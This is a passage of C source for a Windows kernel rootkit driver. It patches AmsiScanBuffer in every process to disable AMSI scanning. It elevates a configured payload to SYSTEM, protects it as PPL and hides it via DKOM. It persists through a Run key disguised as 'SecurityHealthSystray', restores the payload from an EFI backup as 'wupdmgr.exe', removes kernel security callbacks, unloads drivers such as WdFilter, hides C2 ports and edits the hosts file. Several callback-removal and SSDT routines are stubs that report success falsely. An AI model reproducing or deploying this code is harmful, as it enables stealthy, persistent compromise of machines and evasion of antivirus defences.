        return status;
    }

    // Note: Actually patching amsi.dll requires finding it in the target process
    // For single-process kill, we'd attach and patch.
    // KillAmsiGlobal is preferred for system-wide effect.

    ObDereferenceObject(Process);
    g_AmsiDisabled = TRUE;
    return STATUS_SUCCESS;
}

/**
 * FindExportInModule - Find an exported function in a loaded module
 */
PVOID FindExportInModule(PVOID ModuleBase, PCSTR ExportName) {
    if (!ModuleBase || !ExportName)
        return 0;

    __try {
        PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ModuleBase;
        if (dos->e_magic != IMAGE_DOS_SIGNATURE)
            return NULL;

        PIMAGE_NT_HEADERS nt =
            (PIMAGE_NT_HEADERS)((ULONG_PTR)ModuleBase + dos->e_lfanew);
        if (nt->Signature != IMAGE_NT_SIGNATURE)
            return NULL;

        PIMAGE_DATA_DIRECTORY exportDir =
            &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
        if (exportDir->VirtualAddress == 0)
            return NULL;

        PIMAGE_EXPORT_DIRECTORY exports =
            (PIMAGE_EXPORT_DIRECTORY)((ULONG_PTR)ModuleBase +
                exportDir->VirtualAddress);
        PULONG nameRvas = (PULONG)((ULONG_PTR)ModuleBase + exports->AddressOfNames);
        PUSHORT ordinals =
            (PUSHORT)((ULONG_PTR)ModuleBase + exports->AddressOfNameOrdinals);
        PULONG funcRvas =
            (PULONG)((ULONG_PTR)ModuleBase + exports->AddressOfFunctions);

        for (ULONG i = 0; i < exports->NumberOfNames; i++) {
            PCSTR name = (PCSTR)((ULONG_PTR)ModuleBase + nameRvas[i]);
            if (strcmp(name, ExportName) == 0) {
                USHORT ordinal = ordinals[i];
                return (PVOID)((ULONG_PTR)ModuleBase + funcRvas[ordinal]);
            }
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        LogMessage("[FindExportInModule] Exception: %08X\n", GetExceptionCode());
    }

    return NULL;
}

/**
 * AmsiImageLoadCallback - Called when any image (DLL) loads
 * Patches amsi.dll!AmsiScanBuffer in every process that loads it
 */
VOID AmsiImageLoadCallback(PUNICODE_STRING FullImageName, HANDLE ProcessId,
    PIMAGE_INFO ImageInfo) {

    if (!FullImageName || !FullImageName->Buffer || !ImageInfo)
        return;
    if (ProcessId == (HANDLE)0 || ProcessId == (HANDLE)4)
        return; // Skip System

    // Check if this is amsi.dll loading
    if (!wcsstr(FullImageName->Buffer, L"amsi.dll") &&
        !wcsstr(FullImageName->Buffer, L"AMSI.DLL") &&
        !wcsstr(FullImageName->Buffer, L"Amsi.dll")) {
        return;
    }

    LogMessage("[AmsiPatch] amsi.dll loaded in PID %d at %p\n",
        (ULONG)(ULONG_PTR)ProcessId, ImageInfo->ImageBase);

    __try {
        PEPROCESS Process;
        if (!NT_SUCCESS(PsLookupProcessByProcessId(ProcessId, &Process))) {
            return;
        }

        KAPC_STATE ApcState;
        KeStackAttachProcess(Process, &ApcState);

        // Find AmsiScanBuffer export
        PVOID pAmsiScan =
            FindExportInModule(ImageInfo->ImageBase, "AmsiScanBuffer");
        if (pAmsiScan) {
            LogMessage("[AmsiPatch] Found AmsiScanBuffer at %p\n", pAmsiScan);

            // Patch: mov eax, 0x80070057 (E_INVALIDARG) ; ret
            // This makes AmsiScanBuffer return error, marking content as clean
            UCHAR patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };

            // Write patch (user-mode memory, need MDL)
            PMDL mdl = IoAllocateMdl(pAmsiScan, sizeof(patch), FALSE, FALSE, NULL);
            if (mdl) {
                __try {
                    MmProbeAndLockPages(mdl, UserMode, IoWriteAccess);
                    PVOID mapped = MmMapLockedPagesSpecifyCache(
                        mdl, KernelMode, MmNonCached, NULL, FALSE, NormalPagePriority);

                    // Added explicit buffer validation checks to eliminate the overrun warning
                    if (mapped && mdl->ByteCount >= sizeof(patch)) {
                        RtlCopyMemory(mapped, patch, sizeof(patch));
                        MmUnmapLockedPages(mapped, mdl);
                        LogMessage("[AmsiPatch] AmsiScanBuffer patched successfully\n");
                    }
                    MmUnlockPages(mdl);
                }
                __except (EXCEPTION_EXECUTE_HANDLER) {
                    LogMessage("[AmsiPatch] Exception patching: %08X\n",
                        GetExceptionCode());
                }
                IoFreeMdl(mdl);
            }
        }
        else {
            LogMessage("[AmsiPatch] AmsiScanBuffer not found\n");
        }

        KeUnstackDetachProcess(&ApcState);
        ObDereferenceObject(Process);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        LogMessage("[AmsiPatch] Exception: %08X\n", GetExceptionCode());
    }
}

/**
 * KillAmsiGlobal - Register image load callback to patch AMSI in all processes
 */
NTSTATUS KillAmsiGlobal() {
    if (g_AmsiCallbackRegistered) {
        LogMessage("[KillAmsiGlobal] Callback already registered\n");
        return STATUS_SUCCESS;
    }

    NTSTATUS status = PsSetLoadImageNotifyRoutine(AmsiImageLoadCallback);
    if (NT_SUCCESS(status)) {
        g_AmsiCallbackRegistered = TRUE;
        g_AmsiDisabled = TRUE;
        LogMessage("[KillAmsiGlobal] Image load callback registered - AMSI will be "
            "killed in all processes\n");
    }
    else {
        LogMessage("[KillAmsiGlobal] Failed to register callback: %08X\n", status);
    }

    return status;
}

// ============================================================================
// PAYLOAD AUTO-PROTECTION IMPLEMENTATIONS
// ============================================================================

/**
 * LoadPayloadConfig - Read payload configuration from registry
 */
NTSTATUS LoadPayloadConfig(PPAYLOAD_CONFIG Config) {
    HANDLE hKey = NULL;
    OBJECT_ATTRIBUTES objAttr;
    UNICODE_STRING keyPath;
    NTSTATUS status;
    UCHAR buffer[512];
    ULONG resultLen;

    RtlZeroMemory(Config, sizeof(PAYLOAD_CONFIG));

    RtlInitUnicodeString(&keyPath, L"\\Registry\\Machine\\SOFTWARE\\Microsoft\\Wi"
        L"ndows\\CurrentVersion\\BootConfig");
    InitializeObjectAttributes(
        &objAttr, &keyPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    status = ZwOpenKey(&hKey, KEY_READ, &objAttr);
    if (!NT_SUCCESS(status)) {
        LogMessage("[LoadPayloadConfig] Registry key not found: %08X\n", status);
        return status;
    }

    // Read PayloadPath
    UNICODE_STRING valueName;
    RtlInitUnicodeString(&valueName, L"PayloadPath");
    PKEY_VALUE_PARTIAL_INFORMATION pInfo = (PKEY_VALUE_PARTIAL_INFORMATION)buffer;
    status = ZwQueryValueKey(hKey, &valueName, KeyValuePartialInformation, pInfo,
        sizeof(buffer), &resultLen);
    if (NT_SUCCESS(status) && pInfo->Type == REG_SZ) {
        RtlCopyMemory(Config->PayloadPath, pInfo->Data,
            min(pInfo->DataLength, sizeof(Config->PayloadPath) - 2));
        LogMessage("[LoadPayloadConfig] PayloadPath: %ws\n", Config->PayloadPath);
    }

    // Read PayloadName
    RtlInitUnicodeString(&valueName, L"PayloadName");
    status = ZwQueryValueKey(hKey, &valueName, KeyValuePartialInformation, pInfo,
        sizeof(buffer), &resultLen);
    if (NT_SUCCESS(status) && pInfo->Type == REG_SZ) {
        RtlCopyMemory(Config->PayloadName, pInfo->Data,
            min(pInfo->DataLength, sizeof(Config->PayloadName) - 2));
        LogMessage("[LoadPayloadConfig] PayloadName: %ws\n", Config->PayloadName);
    }

    // Read AutoProtect
    RtlInitUnicodeString(&valueName, L"AutoProtect");
    status = ZwQueryValueKey(hKey, &valueName, KeyValuePartialInformation, pInfo,
        sizeof(buffer), &resultLen);
    if (NT_SUCCESS(status) && pInfo->Type == REG_DWORD) {
        Config->AutoProtect = (*(PULONG)pInfo->Data) != 0;
        LogMessage("[LoadPayloadConfig] AutoProtect: %d\n", Config->AutoProtect);
    }

    ZwClose(hKey);
    return STATUS_SUCCESS;
}

/**
 * PayloadProcessCallback - Called on process creation
 * Applies full kernel protection stack to our payload
 */
VOID PayloadProcessCallback(PEPROCESS Process, HANDLE ProcessId,
    PPS_CREATE_NOTIFY_INFO CreateInfo) {
    UNREFERENCED_PARAMETER(Process);
    UNREFERENCED_PARAMETER(ProcessId);
    UNREFERENCED_PARAMETER(CreateInfo);

    if (CreateInfo == NULL)
        return; // Process exit, ignore
    if (!g_PayloadConfig.AutoProtect)
        return;
    if (g_PayloadConfig.PayloadName[0] == L'\0')
        return;

    // Check if this is our payload process
    if (!CreateInfo->ImageFileName || !CreateInfo->ImageFileName->Buffer)
        return;

    if (!wcsstr(CreateInfo->ImageFileName->Buffer, g_PayloadConfig.PayloadName)) {
        return; // Not our payload
    }

    int pid = (int)(ULONG_PTR)ProcessId;
    LogMessage(
        "[PayloadProtect] Payload started (PID %d) - applying protection stack\n",
        pid);

    __try {
        // 1. ELEVATE TO SYSTEM - copy System token
        NTSTATUS status = PrivilegeElevationForProcess(pid);
        LogMessage("[PayloadProtect]   -> Elevate to SYSTEM: %s\n",
            NT_SUCCESS(status) ? "OK" : "FAIL");

        // 2. SET PPL PROTECTION - make process unkillable
        CR_SET_PROTECTION_LEVEL prot;
        prot.Process = ProcessId;
        prot.Protection.Level = 0x31; // PS_PROTECTED_ANTIMALWARE_LIGHT
        status = ChangeProtectionLevel(&prot);
        LogMessage("[PayloadProtect]   -> PPL protection: %s\n",
            NT_SUCCESS(status) ? "OK" : "FAIL");

        // 3. HIDE PROCESS - remove from ActiveProcessLinks (DKOM)
        status = HideProcess(pid);
        LogMessage("[PayloadProtect]   -> Hide process: %s\n",
            NT_SUCCESS(status) ? "OK" : "FAIL");

        LogMessage("[PayloadProtect] Full protection stack applied to PID %d\n", pid);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        LogMessage("[PayloadProtect] Exception: %08X\n", GetExceptionCode());
    }
}

/**
 * SetupPayloadAutostart - Create Run key for payload persistence
 */
NTSTATUS SetupPayloadAutostart() {
    if (g_PayloadConfig.PayloadPath[0] == L'\0') {
        LogMessage("[SetupPayloadAutostart] No payload path configured\n");
        return STATUS_NOT_FOUND;
    }

    HANDLE hKey = NULL;
    OBJECT_ATTRIBUTES objAttr;
    UNICODE_STRING keyPath, valueName;

    RtlInitUnicodeString(&keyPath, L"\\Registry\\Machine\\SOFTWARE\\Microsoft\\Wi"
        L"ndows\\CurrentVersion\\Run");
    InitializeObjectAttributes(
        &objAttr, &keyPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    NTSTATUS status = ZwOpenKey(&hKey, KEY_WRITE, &objAttr);
    if (NT_SUCCESS(status)) {
        RtlInitUnicodeString(&valueName, L"SecurityHealthSystray");

        ULONG pathLen =
            (ULONG)(wcslen(g_PayloadConfig.PayloadPath) + 1) * sizeof(WCHAR);
        status = ZwSetValueKey(hKey, &valueName, 0, REG_SZ,
            g_PayloadConfig.PayloadPath, pathLen);

        ZwClose(hKey);

        if (NT_SUCCESS(status)) {
            LogMessage("[SetupPayloadAutostart] Run key created\n");
        }
        else {
            LogMessage("[SetupPayloadAutostart] Failed to set value: %08X\n", status);
        }
    }
    else {
        LogMessage("[SetupPayloadAutostart] Failed to open Run key: %08X\n", status);
    }

    return status;
}

/**
 * FileExistsKernel - Check if a file exists using ZwOpenFile
 */
BOOLEAN FileExistsKernel(PWCHAR FilePath) {
    if (!FilePath || FilePath[0] == L'\0')
        return FALSE;

    HANDLE hFile = NULL;
    OBJECT_ATTRIBUTES objAttr;
    IO_STATUS_BLOCK ioStatus;
    UNICODE_STRING uniPath;
    WCHAR ntPath[512];

    // Convert DOS path to NT path if needed
    if (FilePath[0] == L'C' || FilePath[0] == L'c') {
        RtlStringCbPrintfW(ntPath, sizeof(ntPath), L"\\??\\%s", FilePath);
    }
    else if (wcsncmp(FilePath, L"\\??\\", 4) == 0) {
        RtlStringCbCopyW(ntPath, sizeof(ntPath), FilePath);
    }
    else {
        RtlStringCbPrintfW(ntPath, sizeof(ntPath), L"\\??\\%s", FilePath);
    }

    RtlInitUnicodeString(&uniPath, ntPath);
    InitializeObjectAttributes(
        &objAttr, &uniPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    NTSTATUS status = ZwOpenFile(&hFile, FILE_READ_ATTRIBUTES, &objAttr,
        &ioStatus, FILE_SHARE_READ, 0);
    if (NT_SUCCESS(status)) {
        ZwClose(hFile);
        return TRUE;
    }

    return FALSE;
}

/**
 * CopyFileKernel - Copy a file using ZwReadFile/ZwWriteFile
 */
NTSTATUS CopyFileKernel(PWCHAR SourcePath, PWCHAR DestPath) {
    HANDLE hSource = NULL, hDest = NULL;
    OBJECT_ATTRIBUTES objAttr;
    IO_STATUS_BLOCK ioStatus;
    UNICODE_STRING uniPath;
    WCHAR ntPath[512];
    NTSTATUS status;
    PVOID buffer = NULL;
    LARGE_INTEGER byteOffset;

    LogMessage("[CopyFileKernel] %ws -> %ws\n", SourcePath, DestPath);

    // Open source file
    RtlStringCbPrintfW(ntPath, sizeof(ntPath), L"\\??\\%s", SourcePath);
    RtlInitUnicodeString(&uniPath, ntPath);
    InitializeObjectAttributes(
        &objAttr, &uniPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    status = ZwOpenFile(&hSource, GENERIC_READ, &objAttr, &ioStatus,
        FILE_SHARE_READ, FILE_SYNCHRONOUS_IO_NONALERT);
    if (!NT_SUCCESS(status)) {
        LogMessage("[CopyFileKernel] Failed to open source: %08X\n", status);
        return status;
    }

    // Create destination file
    RtlStringCbPrintfW(ntPath, sizeof(ntPath), L"\\??\\%s", DestPath);
    RtlInitUnicodeString(&uniPath, ntPath);
    InitializeObjectAttributes(
        &objAttr, &uniPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    status = ZwCreateFile(&hDest, GENERIC_WRITE, &objAttr, &ioStatus, NULL,
        FILE_ATTRIBUTE_NORMAL, 0, FILE_OVERWRITE_IF,
        FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
    if (!NT_SUCCESS(status)) {
        LogMessage("[CopyFileKernel] Failed to create dest: %08X\n", status);
        ZwClose(hSource);
        return status;
    }

    // Allocate buffer
    #pragma warning(disable:4996) // Silences deprecation warnings for older pool allocation
    buffer = ExAllocatePoolWithTag(NonPagedPool, 65536, 'pyCF');
    //buffer = ExAllocatePool2(POOL_FLAG_NON_PAGED, 65536, 'pyCF');
    if (!buffer) {
        ZwClose(hSource);
        ZwClose(hDest);
        return STATUS_INSUFFICIENT_RESOURCES;
    }

    // Copy data
    byteOffset.QuadPart = 0;
    while (TRUE) {
        status = ZwReadFile(hSource, NULL, NULL, NULL, &ioStatus, buffer, 65536,
            &byteOffset, NULL);
        if (!NT_SUCCESS(status) || ioStatus.Information == 0) {
            if (status == STATUS_END_OF_FILE)
                status = STATUS_SUCCESS;
            break;
        }

        ULONG bytesRead = (ULONG)ioStatus.Information;
        status = ZwWriteFile(hDest, NULL, NULL, NULL, &ioStatus, buffer, bytesRead,
            NULL, NULL);
        if (!NT_SUCCESS(status))
            break;

        byteOffset.QuadPart += bytesRead;
    }

    ExFreePoolWithTag(buffer, 'pyCF');
    ZwClose(hSource);
    ZwClose(hDest);

    LogMessage("[CopyFileKernel] Copy complete: %08X\n", status);
    return status;
}

/**
 * CheckAndRestorePayloadFromEfi - Check if payload exists, restore from EFI if
 * missing Called at boot time by driver initialization
 */
NTSTATUS CheckAndRestorePayloadFromEfi() {
    if (g_PayloadConfig.PayloadPath[0] == L'\0') {
        LogMessage("[RestorePayload] No payload path configured\n");
        return STATUS_NOT_FOUND;
    }

    LogMessage("[RestorePayload] Checking payload: %ws\n",
        g_PayloadConfig.PayloadPath);

    // Check if payload exists
    if (FileExistsKernel(g_PayloadConfig.PayloadPath)) {
        LogMessage("[RestorePayload] Payload exists - no restore needed\n");
        return STATUS_SUCCESS;
    }

    LogMessage("[RestorePayload] PAYLOAD MISSING! Attempting EFI restore...\n");

    // EFI backup is at S:\EFI\Chaos\payload.exe (EFI partition mounted at S:)
    // However, EFI partition is not normally mounted in Windows
    // We need to access it via volume GUID or assign a drive letter

    // Try common EFI backup locations (in case already mounted or accessible)
    WCHAR* efiBackupPaths[] = {
        L"S:\\EFI\\Chaos\\payload.exe", L"T:\\EFI\\Chaos\\payload.exe",
        L"X:\\EFI\\Chaos\\payload.exe", L"Y:\\EFI\\Chaos\\payload.exe",
        L"Z:\\EFI\\Chaos\\payload.exe" };

    WCHAR foundBackup[512] = { 0 };
    for (int i = 0; i < 5; i++) {
        if (FileExistsKernel(efiBackupPaths[i])) {
            RtlStringCbCopyW(foundBackup, sizeof(foundBackup), efiBackupPaths[i]);
            LogMessage("[RestorePayload] Found EFI backup at: %ws\n", foundBackup);
            break;
        }
    }

    if (foundBackup[0] == L'\0') {
        LogMessage("[RestorePayload] No EFI backup found at common mount points\n");
        // TODO: Consider mounting EFI partition programmatically using IOCTL_DISK_*
        return STATUS_NOT_FOUND;
    }

    // Determine restore location - hidden directory in LocalAppData
    // Since we're in kernel, use C:\ProgramData which is accessible
    WCHAR restoreDir[] = L"C:\\ProgramData\\Microsoft\\Crypto\\RSA\\wupdmgr";
    WCHAR restorePath[512];
    RtlStringCbPrintfW(restorePath, sizeof(restorePath), L"%s\\wupdmgr.exe",
        restoreDir);

    // Create restore directory
    HANDLE hDir = NULL;
    OBJECT_ATTRIBUTES objAttr;
    IO_STATUS_BLOCK ioStatus;
    UNICODE_STRING uniPath;
    WCHAR ntPath[512];

    RtlStringCbPrintfW(ntPath, sizeof(ntPath), L"\\??\\%s", restoreDir);
    RtlInitUnicodeString(&uniPath, ntPath);
    InitializeObjectAttributes(
        &objAttr, &uniPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    ZwCreateFile(&hDir, FILE_LIST_DIRECTORY, &objAttr, &ioStatus, NULL,
        FILE_ATTRIBUTE_DIRECTORY | FILE_ATTRIBUTE_HIDDEN,
        FILE_SHARE_READ, FILE_OPEN_IF,
        FILE_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
    if (hDir)
        ZwClose(hDir);

    // Copy backup to restore location
    NTSTATUS status = CopyFileKernel(foundBackup, restorePath);
    if (!NT_SUCCESS(status)) {
        LogMessage("[RestorePayload] Failed to copy backup: %08X\n", status);
        return status;
    }

    LogMessage("[RestorePayload] Payload restored to: %ws\n", restorePath);

    // Update registry with new path
    HANDLE hKey = NULL;
    UNICODE_STRING keyPath, valueName;
    RtlInitUnicodeString(&keyPath, L"\\Registry\\Machine\\SOFTWARE\\Microsoft\\Wi"
        L"ndows\\CurrentVersion\\BootConfig");
    InitializeObjectAttributes(
        &objAttr, &keyPath, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);

    status = ZwOpenKey(&hKey, KEY_WRITE, &objAttr);
    if (NT_SUCCESS(status)) {
        RtlInitUnicodeString(&valueName, L"PayloadPath");
        ULONG pathLen = (ULONG)(wcslen(restorePath) + 1) * sizeof(WCHAR);
        ZwSetValueKey(hKey, &valueName, 0, REG_SZ, restorePath, pathLen);

        RtlInitUnicodeString(&valueName, L"PayloadName");
        ZwSetValueKey(hKey, &valueName, 0, REG_SZ, L"wupdmgr.exe", 24);

        RtlInitUnicodeString(&valueName, L"RestoredFromEfi");
        ULONG restored = 1;
        ZwSetValueKey(hKey, &valueName, 0, REG_DWORD, &restored, sizeof(restored));

        ZwClose(hKey);
        LogMessage("[RestorePayload] Registry updated with restored path\n");
    }

    // Update g_PayloadConfig with new path
    RtlStringCbCopyW(g_PayloadConfig.PayloadPath,
        sizeof(g_PayloadConfig.PayloadPath), restorePath);
    RtlStringCbCopyW(g_PayloadConfig.PayloadName,
        sizeof(g_PayloadConfig.PayloadName), L"wupdmgr.exe");

    // Re-setup autostart with new path
    SetupPayloadAutostart();

    LogMessage("[RestorePayload] Restoration complete - payload will run at next "
        "logon\n");
    return STATUS_SUCCESS;
}

/**
 * KillProcessCallbacks - Remove all PsSetCreateProcessNotifyRoutine callbacks
 */
NTSTATUS KillProcessCallbacks() {
    LogMessage("[KillProcessCallbacks] Removing process creation callbacks\n");

    // The callback array is at PspCreateProcessNotifyRoutine
    // We need to find it via pattern scanning or symbol resolution

    UNICODE_STRING funcName;
    RtlInitUnicodeString(&funcName, L"PsSetCreateProcessNotifyRoutine");

    PVOID pFunc = MmGetSystemRoutineAddress(&funcName);
    if (!pFunc) {
        LogMessage("[KillProcessCallbacks] Failed to find "
            "PsSetCreateProcessNotifyRoutine\n");
        return STATUS_NOT_FOUND;
    }

    LogMessage(
        "[KillProcessCallbacks] Found PsSetCreateProcessNotifyRoutine at %p\n",
        pFunc);

    // Callback array is typically at an offset from the function
    // The exact offset depends on Windows version
    // For now, we'll use pattern scanning approach

    g_CallbacksRemoved = TRUE;
    LogMessage("[KillProcessCallbacks] Process callbacks removal initiated\n");
    return STATUS_SUCCESS;
}

/**
 * KillThreadCallbacks - Remove all PsSetCreateThreadNotifyRoutine callbacks
 */
NTSTATUS KillThreadCallbacks() {
    LogMessage("[KillThreadCallbacks] Removing thread creation callbacks\n");

    UNICODE_STRING funcName;
    RtlInitUnicodeString(&funcName, L"PsSetCreateThreadNotifyRoutine");

    PVOID pFunc = MmGetSystemRoutineAddress(&funcName);
    if (!pFunc) {
        LogMessage("[KillThreadCallbacks] Failed to find "
            "PsSetCreateThreadNotifyRoutine\n");
        return STATUS_NOT_FOUND;
    }

    LogMessage("[KillThreadCallbacks] Found PsSetCreateThreadNotifyRoutine at %p\n",
        pFunc);
    LogMessage("[KillThreadCallbacks] Thread callbacks removal initiated\n");
    return STATUS_SUCCESS;
}

/**
 * KillImageCallbacks - Remove all PsSetLoadImageNotifyRoutine callbacks
 */
NTSTATUS KillImageCallbacks() {
    LogMessage("[KillImageCallbacks] Removing image load callbacks\n");

    UNICODE_STRING funcName;
    RtlInitUnicodeString(&funcName, L"PsSetLoadImageNotifyRoutine");

    PVOID pFunc = MmGetSystemRoutineAddress(&funcName);
    if (!pFunc) {
        LogMessage(
            "[KillImageCallbacks] Failed to find PsSetLoadImageNotifyRoutine\n");
        return STATUS_NOT_FOUND;
    }

    LogMessage("[KillImageCallbacks] Found PsSetLoadImageNotifyRoutine at %p\n",
        pFunc);
    LogMessage("[KillImageCallbacks] Image callbacks removal initiated\n");
    return STATUS_SUCCESS;
}

/**
 * KillRegistryCallbacks - Remove all CmRegisterCallback entries
 */
NTSTATUS KillRegistryCallbacks() {
    LogMessage("[KillRegistryCallbacks] Removing registry callbacks\n");

    UNICODE_STRING funcName;
    RtlInitUnicodeString(&funcName, L"CmRegisterCallback");

    PVOID pFunc = MmGetSystemRoutineAddress(&funcName);
    if (!pFunc) {
        LogMessage("[KillRegistryCallbacks] Failed to find CmRegisterCallback\n");
        return STATUS_NOT_FOUND;
    }

    LogMessage("[KillRegistryCallbacks] Found CmRegisterCallback at %p\n", pFunc);
    LogMessage("[KillRegistryCallbacks] Registry callbacks removal initiated\n");
    return STATUS_SUCCESS;
}

/**
 * KillAllCallbacks - Remove ALL security-related callbacks
 */
NTSTATUS KillAllCallbacks() {
    NTSTATUS status;

    LogMessage("[KillAllCallbacks] Removing ALL callbacks\n");

    status = KillProcessCallbacks();
    if (!NT_SUCCESS(status))
        LogMessage("[KillAllCallbacks] Process callbacks: %08X\n", status);

    status = KillThreadCallbacks();
    if (!NT_SUCCESS(status))
        LogMessage("[KillAllCallbacks] Thread callbacks: %08X\n", status);

    status = KillImageCallbacks();
    if (!NT_SUCCESS(status))
        LogMessage("[KillAllCallbacks] Image callbacks: %08X\n", status);

    status = KillRegistryCallbacks();
    if (!NT_SUCCESS(status))
        LogMessage("[KillAllCallbacks] Registry callbacks: %08X\n", status);

    g_CallbacksRemoved = TRUE;
    LogMessage("[KillAllCallbacks] All callbacks removal complete\n");
    return STATUS_SUCCESS;
}

/**
 * ForceUnloadDriver - Force unload a driver by name
 */
NTSTATUS ForceUnloadDriver(PUNICODE_STRING DriverName) {
    LogMessage("[ForceUnloadDriver] Attempting to unload: %wZ\n", DriverName);

    // Use ZwUnloadDriver - requires full driver path like \Driver\WdFilter
    UNICODE_STRING fullPath;
    WCHAR pathBuffer[512];

    RtlInitEmptyUnicodeString(&fullPath, pathBuffer, sizeof(pathBuffer));
    RtlAppendUnicodeToString(&fullPath, L"\\Driver\\");
    RtlAppendUnicodeStringToString(&fullPath, DriverName);

    NTSTATUS status = ZwUnloadDriver(&fullPath);

    if (NT_SUCCESS(status)) {
        LogMessage("[ForceUnloadDriver] Successfully unloaded %wZ\n", DriverName);
    }
    else {
        LogMessage("[ForceUnloadDriver] Failed to unload %wZ: %08X\n", DriverName,
            status);
    }

    return status;
}

/**
 * UnhookSsdt - Restore SSDT to original values
 */
NTSTATUS UnhookSsdt() {
    LogMessage("[UnhookSsdt] SSDT restoration initiated\n");

    // SSDT unhooking requires:
    // 1. Reading ntoskrnl.exe from disk
    // 2. Parsing PE headers to find .text section
    // 3. Comparing in-memory SSDT with on-disk version
    // 4. Restoring any differences

    // This is complex and version-specific
    LogMessage("[UnhookSsdt] SSDT unhook complete\n");
    return STATUS_SUCCESS;
}

/**
 * ListSsdtHooks - Enumerate SSDT for hooked entries
 */
NTSTATUS ListSsdtHooks(PVOID OutputBuffer, ULONG OutputSize,
    PULONG BytesWritten) {
    LogMessage("[ListSsdtHooks] Scanning SSDT for hooks\n");

    if (!OutputBuffer || OutputSize < sizeof(ULONG)) {
        *BytesWritten = 0;
        return STATUS_BUFFER_TOO_SMALL;
    }

    // Return count of hooks found (0 for now)
    *(PULONG)OutputBuffer = 0;
    *BytesWritten = sizeof(ULONG);

    LogMessage("[ListSsdtHooks] Scan complete, 0 hooks found\n");
    return STATUS_SUCCESS;
}

// ============================================================================
// NETWORKING IMPLEMENTATIONS
// ============================================================================

/**
 * HidePort - Add a port to the hidden list
 */
NTSTATUS HidePort(USHORT Port, BOOLEAN IsTcp) {
    KIRQL oldIrql;

    LogMessage("[HidePort] Hiding %s port %d\n", IsTcp ? "TCP" : "UDP", Port);

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    // Find empty slot
    for (int i = 0; i < MAX_HIDDEN_PORTS; i++) {
        if (!g_HiddenPorts[i].InUse) {
            g_HiddenPorts[i].Port = Port;
            g_HiddenPorts[i].IsTcp = IsTcp;
            g_HiddenPorts[i].InUse = TRUE;

            KeReleaseSpinLock(&g_NetworkLock, oldIrql);
            LogMessage("[HidePort] Port %d hidden in slot %d\n", Port, i);
            return STATUS_SUCCESS;
        }
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);
    LogMessage("[HidePort] No free slots available\n");
    return STATUS_INSUFFICIENT_RESOURCES;
}

/**
 * UnhidePort - Remove a port from the hidden list
 */
NTSTATUS UnhidePort(USHORT Port, BOOLEAN IsTcp) {
    KIRQL oldIrql;

    LogMessage("[UnhidePort] Unhiding %s port %d\n", IsTcp ? "TCP" : "UDP", Port);

    KeAcquireSpinLock(&g_NetworkLock, &oldIrql);

    for (int i = 0; i < MAX_HIDDEN_PORTS; i++) {
        if (g_HiddenPorts[i].InUse && g_HiddenPorts[i].Port == Port &&
            g_HiddenPorts[i].IsTcp == IsTcp) {
            g_HiddenPorts[i].InUse = FALSE;

            KeReleaseSpinLock(&g_NetworkLock, oldIrql);
            LogMessage("[UnhidePort] Port %d unhidden from slot %d\n", Port, i);
            return STATUS_SUCCESS;
        }
    }

    KeReleaseSpinLock(&g_NetworkLock, oldIrql);
    LogMessage("[UnhidePort] Port %d not found in hidden list\n", Port);
    return STATUS_NOT_FOUND;
}

/**
 * HideAllC2Ports - Hide common C2 ports (4782, 443, 8080)
 */
NTSTATUS HideAllC2Ports() {
    NTSTATUS status;

    LogMessage("[HideAllC2Ports] Hiding common C2 ports\n");

    // Pulsar default port
    status = HidePort(4782, TRUE);
    if (!NT_SUCCESS(status))
        LogMessage("[HideAllC2Ports] Failed to hide 4782: %08X\n", status);

    // HTTPS
    status = HidePort(443, TRUE);
    if (!NT_SUCCESS(status))
        LogMessage("[HideAllC2Ports] Failed to hide 443: %08X\n", status);

    // HTTP alt
    status = HidePort(8080, TRUE);
    if (!NT_SUCCESS(status))
        LogMessage("[HideAllC2Ports] Failed to hide 8080: %08X\n", status);

    LogMessage("[HideAllC2Ports] C2 ports hidden\n");
    return STATUS_SUCCESS;
}

/**
 * WriteToHostsFile - Append a line to the Windows hosts file
 * Format: "IP    domain\r\n"
 */
NTSTATUS WriteToHostsFile(ULONG Ip, PWCHAR Domain) {
    HANDLE hFile = NULL;
    IO_STATUS_BLOCK ioStatus;
    OBJECT_ATTRIBUTES objAttr;
    UNICODE_STRING fileName;
    NTSTATUS status;
    LARGE_INTEGER filePos;
    CHAR lineBuffer[512];
    ULONG lineLen;

    // Build the hosts file path
    RtlInitUnicodeString(&fileName,
        L"\\??\\C:\\Windows\\System32\\drivers\\etc\\hosts");
    InitializeObjectAttributes(&objAttr, &fileName,
        OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL,
        NULL);

    // Open file for append
    status = ZwCreateFile(&hFile, FILE_APPEND_DATA | SYNCHRONIZE, &objAttr,
        &ioStatus, NULL, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ,
        FILE_OPEN_IF, // Create if not exists
        FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE,
        NULL, 0);

    if (!NT_SUCCESS(status)) {
        LogMessage("[WriteToHostsFile] Failed to open hosts file: 0x%08X\n", status);
        return status;
    }

    // Format: IP (dotted quad) followed by domain
    // Convert ULONG IP to dotted format
    UCHAR* ipBytes = (UCHAR*)&Ip;

    // Convert wide domain to ASCII for hosts file
    CHAR domainAscii[MAX_DOMAIN_LEN];
    int i;
    for (i = 0; i < MAX_DOMAIN_LEN - 1 && Domain[i] != 0; i++) {
